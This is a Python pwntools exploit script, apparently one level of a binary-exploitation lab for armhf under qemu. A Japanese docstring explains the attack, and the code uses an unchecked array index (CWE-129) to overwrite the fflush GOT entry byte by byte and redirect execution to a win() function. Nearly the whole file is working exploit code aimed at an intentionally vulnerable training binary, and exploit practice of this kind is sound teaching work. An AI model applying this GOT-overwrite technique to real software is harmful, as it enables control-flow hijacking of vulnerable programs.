"""Lv23: 範囲検査の無い添字（CWE-129）で未解決 GOT を書き換える（armhf）。

題材は 3 アーキ共通の `hello_idx.c`（`-marm` でビルド）。32bit なのでポインタは 4 バイト。

**armhf はベースが動かない。** qemu-arm はゲストの ASLR を実装しないので
（`tests/test_qemu_api_parity.py` の注記どおり）、実行のたびに同じ配置になる。実測:

  * 未解決の `fflush` GOT = `0x400508`、`win` = `0x400690`
  * `0x400000` は qemu が 32bit のゲストを写した先頭で、ゲストのアドレスはこの
    低位アドレスと一致する（GOT に `0x690` を入れると SIGSEGV、`0x400690` で通る）

書く前に未解決 GOT の実際の値を /proc で読み、違うバイトだけを書く（仮定を置かないので、
qemu の読み込み方が変わっても黙って壊れない）。

インデックス `i = (GOT + k) - grid` は相対オフセットなので、ベースの話とは無関係に
そのまま使える。canary はリターンアドレスしか守らず、NX はコード再利用を止めず、
PIE は相対書き込みを止めない。**範囲検査の欠如を止めるのは呼び出し側の検査だけ**。
"""
from .common import *  # noqa: F401,F403

from pwn import ELF

from armhfqemu import guest_base, read_guest, read_guest_when

from . import marker as stage_marker

PTR = 4


def run() -> bool:
    from .registry import LEVELS

    name = LEVELS["Lv23"]["binary"]
    elf = ELF(binary(name), checksec=False)
    win, grid, got = elf.sym["win"], elf.sym["grid"], elf.got["fflush"]

    io = spawn(name)
    host = guest_base(name, io.pid)
    if host is None:
        log.failure("ゲストのベースを maps から取れない")
        io.close()
        return False
    # リロケート済みの値（>= host）が来るまで待つ。read_guest は「安定」しか見ないので、
    # ローダが書く前のリンク時の値（実測 armhf: 0x508）を掴むと偽の FAIL になる。
    raw = read_guest_when(io.pid, host + got, PTR, lambda v: v >= host)
    if raw is None:
        log.failure("未解決 GOT を /proc/<pid>/mem から読めない")
        io.close()
        return False
    orig = int.from_bytes(raw, "little")
    target = host + win               # ゲストのアドレスはホストの低位アドレスと一致する
    log.info(f"base={host:#x} win={target:#x} fflush@got(未解決)={orig:#x} grid={grid:#x}")
    if orig in (0, target):
        log.failure("未解決 GOT の値が想定外（すでに解決済み？ -z lazy でビルドした？）")
        io.close()
        return False

    wrote = []
    for k in range(PTR):
        if (orig >> (8 * k)) & 0xFF == (target >> (8 * k)) & 0xFF:
            continue
        idx, val = got + k - grid, (target >> (8 * k)) & 0xFF
        io.sendline(f"{idx}".encode())
        io.sendline(f"{val}".encode())
        wrote.append(f"byte{k}={val:#04x}@grid[{idx}]")
    log.info(f"書き換えたのは下位 {len(wrote)} バイト（上位 {PTR - len(wrote)} バイトはそのまま）: "
             + ", ".join(wrote))

    io.shutdown("send")    # EOF → ループ脱出 → fflush(stdout) → win()
    out = io.recvall(timeout=5).decode(errors="replace")
    rc = io.poll()
    io.close()
    print(out[-300:])
    log.info(f"exit status = {rc}")
    return stage_marker(23) in out and rc == 0
